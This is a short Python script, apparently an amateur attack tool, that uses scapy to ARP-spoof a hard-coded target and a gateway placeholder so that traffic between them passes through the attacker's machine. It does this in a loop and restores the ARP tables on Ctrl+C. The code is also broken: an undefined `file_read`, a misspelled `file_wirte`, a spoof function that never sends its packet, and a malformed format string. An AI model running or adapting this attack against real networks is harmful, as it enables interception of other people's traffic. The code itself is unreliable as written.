from scapy.all import *
from scapy.layers.l2 import ARP,Ether

def enable_ip_route():
    file_path = '/proc/sys/net/ipv4/ip_forward'
    with open(file_path,'wt') as file:
        if file_read == 1:
            pass
        else:
            file_wirte('1')


def get_mac(ip):
    answered, unanswered = srp(Ether(dst = 'ff:ff:ff:ff:ff:ff')/ARP(pdst = ip),verbose = 0)
    if answered:
        return answered[0][1].src


def spoof(target_ip, host_ip):
    target_mac = get_mac(target_ip)
    art_response = ARP(pdst = target_ip, hwdst = target_mac, psrc = host_ip, op = 'is_at')
    self_mac = ARP().hwsrc
    print("[+] Send to : {} is_at {}".format(target_ip,host_ip,self_mac))

def restore(target_ip, host_ip):
    target_mac = get_mac(target_ip)
    host_mac = get_mac(host_ip)
    arp_response = ARP(pdst = target_ip, hwdst = target_mac, psrc = host_ip, hwsrc = host_mac)
    send(arp_response,verbose = 0, count =5)
    print("[+] Send to {] : {} is_at {}".format(target_ip,host_ip,host_mac))

target_ip = '109.146.0.1'
host_ip = 'gateway ip'
enable_ip_route()

try:
    while True:
        spoof(target_ip,host_ip)
        spoof(host_ip,target_ip)
        time.sleep(1)
except KeyboardInterrupt:
    print("[+] Datcated CTRL + C, restoring the network.." )
    restore(target_ip,host_ip)
    restore(host_ip,target_ip)